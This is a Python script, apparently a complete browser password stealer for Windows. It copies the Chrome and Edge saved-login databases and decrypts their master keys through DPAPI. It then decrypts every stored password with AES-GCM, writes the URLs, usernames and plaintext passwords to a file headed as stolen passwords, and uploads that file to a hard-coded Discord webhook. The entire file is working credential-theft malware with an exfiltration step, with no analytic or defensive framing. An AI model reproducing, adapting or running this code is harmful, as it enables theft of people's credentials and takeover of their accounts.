import os
import json
import base64
import sqlite3
import shutil
import requests
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.backends import default_backend
import win32crypt
import socket

SESSION_ID = socket.gethostname()

def get_master_key(path):
    try:
        with open(path, "r", encoding="utf-8") as f:
            local_state = json.loads(f.read())
        master_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])[5:]
        return win32crypt.CryptUnprotectData(master_key, None, None, None, 0)[1]
    except:
        return None

def decrypt_password_advanced(buff, master_key):
    try:
        iv = buff[3:15]
        payload = buff[15:]
        cipher = Cipher(algorithms.AES(master_key), modes.GCM(iv), backend=default_backend())
        decrypted_pass = cipher.decryptor().update(payload) + cipher.decryptor().finalize()
        return decrypted_pass[:-16].decode('utf-8')
    except:
        try: 
            return str(win32crypt.CryptUnprotectData(buff, None, None, None, 0)[1])
        except: 
            return ""

def grab_all_passwords():
    results = {}
    chrome_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local", "Google", "Chrome", "User Data", "Default", "Login Data")
    if os.path.exists(chrome_path):
        master_key_chrome = get_master_key(os.path.join(os.environ["USERPROFILE"], "AppData", "Local", "Google", "Chrome", "User Data", "Local State"))
        temp_db_chrome = "ChromeData.db"
        shutil.copyfile(chrome_path, temp_db_chrome)
        db = sqlite3.connect(temp_db_chrome)
        cursor = db.cursor()
        cursor.execute("select action_url, username_value, password_value from logins")
        for row in cursor.fetchall():
            url, user, enc_pass = row[0], row[1], row[2]
            dec_pass = decrypt_password_advanced(enc_pass, master_key_chrome)
            if user or dec_pass:
                results[url] = [user, dec_pass]
        db.close()
        os.remove(temp_db_chrome)

    edge_path = os.path.join(os.environ['USERPROFILE'], r'AppData\Local\Microsoft\Edge\User Data\Default\Login Data')
    if os.path.exists(edge_path):
        master_key_edge = get_master_key(os.path.join(os.environ['USERPROFILE'], r'AppData\Local\Microsoft\Edge\User Data\Local State'))
        temp_db_edge = "Loginvault.db"
        shutil.copy2(edge_path, temp_db_edge)
        conn = sqlite3.connect(temp_db_edge)
        cursor = conn.cursor()
        cursor.execute("SELECT action_url, username_value, password_value FROM logins")
        for r in cursor.fetchall():
            url, user, enc_pass = r[0], r[1], r[2]
            dec_pass = decrypt_password_advanced(enc_pass, master_key_edge)
            if user != "" or dec_pass != "":
                results[url] = [user, dec_pass]
        conn.close()
        os.remove(temp_db_edge)

    return results

def main():
    passwords = grab_all_passwords()
    
    file_content = f"-list of stolen passwords-\n"
    if not passwords:
        file_content += "no passwords found."
    else:
        for url, info in passwords.items():
            file_content += f"URL: {url}\nUser: {info[0]}\nPass: {info[1]}\n{'-'*30}\n"

    temp_filename = f"passwords({SESSION_ID}).txt"
    with open(temp_filename, "w", encoding="utf-8") as f:
        f.write(file_content)

    webhook_url = "https://discord.com/api/webhooks/1580186638762639381/KuKR5E09jezqCtuISo0w55bJ0DOchkGe-aNS2_-AJ2AA5nXZJz0Nm2FRtWS4j9aT5ci2"
    
    try:
        with open(temp_filename, "rb") as f:
            response = requests.post(webhook_url, files={'file': (temp_filename, f)})
            if response.status_code == 200:
                print(" done")
            else:
                print(f" error when sending: {response.status_code}")
    except Exception as e:
        print(f" error: {e}")

if __name__ == "__main__":
    main()
